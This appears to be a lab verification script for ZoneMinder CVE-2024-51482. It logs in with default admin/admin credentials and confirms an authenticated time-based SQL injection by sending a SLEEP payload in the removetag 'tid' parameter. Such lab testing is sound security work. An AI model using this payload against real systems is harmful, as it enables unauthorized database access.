#!/usr/bin/env python3
"""Exercise the real ZoneMinder CVE-2024-51482 endpoint in the isolated Lab."""
from __future__ import annotations

import http.cookiejar
import time
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://127.0.0.1"
HEADERS = {"User-Agent": "Mozilla/5.0", "Host": "cctv.ttp"}


def main() -> None:
    cookies = http.cookiejar.CookieJar()
    session = build_opener(HTTPCookieProcessor(cookies))

    login = urlencode({
        "username": "admin",
        "password": "admin",
        "action": "login",
        "view": "postlogin",
    }).encode("ascii")
    request = Request(f"{BASE}/zm/index.php", data=login, headers=HEADERS, method="POST")
    with session.open(request, timeout=10) as response:
        login_status = response.status
        login_url = response.geturl()
        login_body = response.read()

    if not any(cookie.name == "ZMSESSID" for cookie in cookies):
        body_excerpt = login_body[:600].decode("utf-8", "replace")
        raise SystemExit(
            "ZoneMinder admin login did not create a ZMSESSID session: "
            f"status={login_status}, url={login_url}, body={body_excerpt!r}"
        )

    def probe(tid: str) -> float:
        query = urlencode([
            ("view", "request"),
            ("request", "event"),
            ("action", "removetag"),
            ("id", "999999"),
            ("tid", tid),
        ])
        url = f"{BASE}/zm/index.php?{query}"
        started = time.monotonic()
        request = Request(url, headers=HEADERS, method="GET")
        with session.open(request, timeout=12) as response:
            response.read()
        return time.monotonic() - started

    baseline = probe("1")
    payload = "1 AND (SELECT 1 FROM (SELECT(SLEEP(2)))test)"
    injected = probe(payload)
    delay = injected - baseline

    if delay < 1.5:
        raise SystemExit(
            f"CVE-2024-51482 timing oracle did not trigger: baseline={baseline:.2f}s "
            f"injected={injected:.2f}s"
        )

    print(f"CVE-2024-51482 authenticated time-based SQL injection: PASS ({delay:.2f}s delta)")


if __name__ == "__main__":
    main()
